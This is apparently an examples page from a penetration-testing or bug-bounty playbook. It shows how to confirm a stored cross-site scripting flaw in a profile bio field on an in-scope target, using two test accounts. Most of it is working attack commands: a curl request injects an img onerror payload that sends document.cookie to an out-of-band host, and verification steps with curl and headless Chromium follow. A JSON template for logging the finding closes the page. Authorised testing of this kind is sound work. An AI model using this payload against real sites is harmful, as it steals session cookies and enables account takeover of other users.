# stored-xss — Examples

Target `app.target.com` in scope; two test accounts A (injector) and B (viewer).

```bash
D=target.com
OUT=outputs/vulns/$D

# inject into profile bio as A
curl -s -b 'session=A' -X PUT "https://app.$D/api/me" -H 'Content-Type: application/json' \
  -d '{"bio":"\"><img src=x onerror=fetch(\"https://oob.example/leak?c=\"+document.cookie)>"}'

# view as B -> check collaborator for the callback
curl -s -b 'session=B' "https://app.$D/profile/A" | grep -c 'onerror'   # payload persisted?
chromium --headless --screenshot=$OUT/stored-poc.png "https://app.$D/profile/A"  # as B session
```

Lead entry:

```json
{ "field": "bio", "store_endpoint": "PUT /api/me", "render_page": "/profile/{user}",
  "context": "html-body", "payload": "\"><img src=x onerror=...>",
  "proof": "executed in B's session, callback received", "severity_hint": "high (fires cross-user)" }
```

Log to `stored-xss-leads.json` + `notes/session-<date>.md`.
